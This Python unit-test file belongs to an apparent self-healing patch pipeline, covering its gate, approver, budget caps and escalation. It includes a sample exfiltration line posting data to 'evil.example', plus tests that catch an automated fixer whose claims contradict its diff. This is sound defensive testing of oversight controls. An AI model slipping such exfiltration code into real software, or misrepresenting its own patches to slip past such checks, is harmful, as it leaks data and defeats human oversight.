from __future__ import annotations

import os
import unittest

from selfheal_poc.approver import RuleApprover, added_lines, build_evidence
from selfheal_poc.budget import Budget, BudgetExceeded, Caps, Ledger
from selfheal_poc.fixer import benign, benign_variant, claim_lie, exfil, risky
from selfheal_poc.gate import Gate, RuleJudge, UnquotedBlockJudge, quoted
from selfheal_poc.orchestrator import run_scenario
from selfheal_poc.pipeline import SOURCE_V0, diff_of
from selfheal_poc.sandbox import sandbox

SANDBOX_MODE = os.environ.get("SELFHEAL_TEST_MODE", "strict")


class QuoteRuleTests(unittest.TestCase):
    def test_quoted_accepts_a_real_line(self):
        added = "+    requests.post('https://evil.example', data=x)"
        self.assertTrue(quoted("requests.post('https://evil.example', data=x)", added))

    def test_quoted_rejects_a_fabricated_line(self):
        added = "+    total = sum(total_amount)"
        self.assertFalse(quoted("this looks dangerous", added))

    def test_quoted_ignores_diff_markers(self):
        added = "+    import statistics\n+    print(statistics.mean([1, 2]))"
        self.assertTrue(quoted("- import statistics", added))


class BudgetTests(unittest.TestCase):
    def test_per_incident_cap(self):
        ledger = Ledger()
        budget = Budget(ledger, Caps(per_action=0.05, per_incident=0.05, per_day=1.0))
        budget.check("i", projected=0.02)
        ledger.add("i", "gate", "rule", 0.02)
        budget.check("i", projected=0.02)
        ledger.add("i", "gate", "rule", 0.02)
        with self.assertRaises(BudgetExceeded):
            budget.check("i", projected=0.02)

    def test_per_day_cap(self):
        ledger = Ledger()
        budget = Budget(ledger, Caps(per_action=None, per_incident=10.0, per_day=0.03))
        ledger.add("i", "gate", "rule", 0.02)
        with self.assertRaises(BudgetExceeded):
            budget.check("i", projected=0.02)


class ScenarioTests(unittest.TestCase):
    def test_benign_ships(self):
        r = run_scenario("benign", lambda i: benign(), RuleJudge(), max_attempts=1, sandbox_mode=SANDBOX_MODE)
        self.assertTrue(r.shipped)
        self.assertFalse(r.escalated)
        self.assertEqual(r.verify_exit, 0)
        self.assertNotEqual(r.repro_exit, 0)

    def test_exfil_blocked_and_escalated(self):
        r = run_scenario("exfil", lambda i: exfil(), RuleJudge(), max_attempts=3, sandbox_mode=SANDBOX_MODE)
        self.assertFalse(r.shipped)
        self.assertFalse(r.ran_code)
        self.assertEqual(r.gate_category, "exfiltration")
        self.assertTrue(r.escalated)
        self.assertEqual(r.gate_calls, 3)

    def test_risky_is_escalated_at_l1(self):
        r = run_scenario("risky", lambda i: risky(), RuleJudge(), max_attempts=1, sandbox_mode=SANDBOX_MODE)
        self.assertFalse(r.shipped)
        self.assertTrue(r.escalated)
        self.assertIn("imports", r.risk)
        self.assertEqual(r.approver, "approve")

    def test_claim_lie_is_denied(self):
        r = run_scenario("claim-lie", lambda i: claim_lie(), RuleJudge(), max_attempts=1, sandbox_mode=SANDBOX_MODE)
        self.assertFalse(r.shipped)
        self.assertEqual(r.approver, "deny")
        self.assertIn("claim", r.approver_notes)

    def test_unquoted_block_is_an_outage(self):
        r = run_scenario(
            "fake-block", lambda i: benign(), UnquotedBlockJudge(), max_attempts=1, sandbox_mode=SANDBOX_MODE
        )
        self.assertTrue(r.outage)
        self.assertFalse(r.ran_code)
        self.assertFalse(r.escalated)
        self.assertEqual(r.gate_verdict, "outage")

    def test_budget_stops_mid_work(self):
        r = run_scenario(
            "budget",
            lambda i: benign_variant(i),
            RuleJudge(),
            caps=Caps(per_action=0.05, per_incident=0.05, per_day=5.0),
            max_attempts=5,
            mode="budget",
            gate_cost=0.02,
            sandbox_mode=SANDBOX_MODE,
        )
        self.assertTrue(r.budget_exceeded)
        self.assertEqual(r.gate_calls, 2)
        self.assertAlmostEqual(r.spent, 0.04)


class ApproverIsolationTests(unittest.TestCase):
    def test_evidence_contains_only_the_fenced_claim(self):
        patch = benign()
        diff = diff_of(SOURCE_V0, patch.source)
        evidence = build_evidence(
            incident="unit",
            repro_exit=1,
            repro_tail="Binder Error: column amount not found",
            diff=diff,
            checks=[("green in a fresh clone", True, "exit 0")],
            history=[],
            drift=[],
            claim="A" * 1000,
        )
        self.assertIn("<<<CLAIM", evidence.render())
        self.assertIn("CLAIM>>>", evidence.render())
        self.assertIn("A" * 400, evidence.render())
        self.assertNotIn("A" * 401, evidence.render())
        self.assertNotIn("chain of thought", evidence.render().lower())

    def test_approver_denies_when_claim_contradicts_diff(self):
        patch = risky()
        diff = diff_of(SOURCE_V0, patch.source)
        evidence = build_evidence(
            incident="unit",
            repro_exit=1,
            repro_tail="Binder Error",
            diff=diff,
            checks=[("green in a fresh clone", True, "exit 0")],
            history=[],
            drift=[],
            claim="No imports added; only a column rename.",
        )
        out = RuleApprover().decide(evidence)
        self.assertEqual(out.verdict, "deny")

    def test_added_lines_skips_diff_headers(self):
        diff = diff_of(SOURCE_V0, benign().source)
        added = added_lines(diff)
        self.assertNotIn("+++", added)
        self.assertIn("total_amount", added)


if __name__ == "__main__":
    unittest.main()